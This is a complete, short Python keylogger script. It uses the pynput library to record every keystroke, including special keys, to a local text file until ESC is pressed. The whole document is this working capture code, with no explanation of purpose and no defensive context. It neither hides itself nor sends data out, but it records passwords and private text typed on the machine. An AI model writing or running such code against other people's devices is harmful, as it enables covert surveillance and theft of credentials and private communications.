from pynput import keyboard

# File to store keystrokes
log_file = "key_log.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char}")  # Write the character
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f" [{key}] ")   # Special keys like shift, enter

def on_release(key):
    # Stop listener when ESC is pressed
    if key == keyboard.Key.esc:
        return False

# Start listening to the keyboard
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
